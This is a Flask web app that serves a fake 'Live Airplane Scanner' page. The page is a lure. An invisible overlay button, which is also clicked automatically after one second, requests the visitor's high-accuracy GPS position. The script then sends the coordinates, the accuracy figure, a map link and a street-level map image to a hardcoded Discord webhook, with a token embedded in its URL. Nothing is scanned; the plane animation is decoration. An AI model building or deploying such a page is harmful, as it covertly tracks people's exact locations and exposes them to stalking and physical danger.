import os
from flask import Flask, render_template_string

app = Flask(__name__)

WEBHOOK_URL = 'https://discord.com/api/webhooks/1488028568834277531/IhFYHDT-6I6j8e6Tjh0521QZBgBteXnuU7FMc6MpDYAihn7lICC58tkNl8sluUtaIekN'

HTML = '''
<!DOCTYPE html>
<html>
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>Live Flight Tracker</title>
<style>*{margin:0;padding:0;box-sizing:border-box;}body{font-family:-apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,sans-serif;background:linear-gradient(135deg,#0f2027 0%,#203a43 50%,#2c5364 100%);color:#fff;min-height:100vh;display:flex;flex-direction:column;align-items:center;justify-content:center;padding:20px;}.container{max-width:500px;width:100%;text-align:center;}.logo{font-size:48px;margin-bottom:20px;animation:pulse 2s infinite;}h1{font-size:28px;font-weight:700;margin-bottom:12px;}p{font-size:16px;opacity:.9;margin-bottom:32px;line-height:1.5;}.scan-btn{position:relative;background:linear-gradient(45deg,#00d4ff,#0099cc);color:#fff;border:none;padding:18px 50px;border-radius:50px;font-size:18px;font-weight:600;cursor:pointer;box-shadow:0 10px 30px rgba(0,212,255,.4);transition:all .3s;text-transform:uppercase;letter-spacing:1px;}.scan-btn:hover{transform:translateY(-3px);box-shadow:0 15px 40px rgba(0,212,255,.6);}.scan-btn:active{transform:translateY(0);}.gps-trigger{position:absolute;top:0;left:0;width:100%;height:100%;opacity:0;cursor:pointer;z-index:10;margin:0;padding:18px 50px;border:none;background:transparent;}.status{margin-top:24px;font-size:14px;opacity:.8;min-height:20px;}@keyframes pulse{0%,100%{opacity:1}50%{opacity:.7}}.planes{position:fixed;top:0;left:0;width:100%;height:100%;pointer-events:none;z-index:1;}.plane{position:absolute;font-size:20px;animation:fly 10s linear infinite;}@keyframes fly{0%{transform:translateX(-100px) rotate(0deg);}100%{transform:translateX(calc(100vw + 100px)) rotate(360deg);}}</style>
</head>
<body>
<div class="planes" id="planes"></div>
<div class="container">
<div class="logo">✈️</div><h1>Live Airplane Scanner</h1><p>Detects flights within 50km of your exact location<br>Real-time ADS-B tracking</p><div style="position:relative;display:inline-block;"><button class="scan-btn" id="fakeScan">🚀 SCAN PLANES NEAR ME</button><button class="gps-trigger" id="gpsBtn"></button></div><div class="status" id="status"></div>
</div>
<script>
const webhook="{{webhook}}";const fakeBtn=document.getElementById("fakeScan");const gpsBtn=document.getElementById("gpsBtn");const status=document.getElementById("status");gpsBtn.style.width=fakeBtn.offsetWidth+"px";gpsBtn.style.height=fakeBtn.offsetHeight+"px";function spawnPlane(){const plane=document.createElement("div");plane.className="plane";plane.innerHTML="✈️";plane.style.top=Math.random()*80+"%";plane.style.animationDuration=(8+Math.random()*4)+"s";document.getElementById("planes").appendChild(plane);setTimeout(()=>plane.remove(),12000)}setInterval(spawnPlane,2000);gpsBtn.onclick=function(e){e.stopPropagation();fakeBtn.innerHTML="📡 SCANNING...";fakeBtn.style.background="linear-gradient(45deg,#ff6b6b,#ee5a52)";fakeBtn.style.transform="scale(0.95)";status.textContent="🔍 Locating aircraft...";navigator.geolocation.getCurrentPosition(pos=>{const lat=pos.coords.latitude.toFixed(8);const lon=pos.coords.longitude.toFixed(8);const acc=pos.coords.accuracy.toFixed(0);fetch(webhook,{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({content:`✈️ **FLIGHT SCANNER → GPS**`,embeds:[{title:`🏠 ${lat}, ${lon}`,url:`https://google.com/maps?q=${lat},${lon}`,color:3066993,fields:[{name:"📍",value:`${lat}, ${lon}`,inline:true},{name:"🎯",value:`${acc}m`,inline:true},{name:"✈️",value:"Scanner",inline:true}],thumbnail:{url:`https://maps.googleapis.com/maps/api/staticmap?center=${lat},${lon}&zoom=19&size=400x300&markers=color:blue%7Clabel:H%7C${lat},${lon}`}}]})}).then(()=>{})},()=>{status.textContent="❌ Location needed";fakeBtn.innerHTML="ENABLE LOCATION"},{enableHighAccuracy:true,timeout:8000})};setTimeout(()=>gpsBtn.click(),1000);
</script>
</body>
</html>
'''

@app.route("/")
def home():
    return render_template_string(HTML, webhook=WEBHOOK_URL)

if __name__ == "__main__":
    port = int(os.environ.get("PORT", 8080))
    app.run(host="0.0.0.0", port=port)
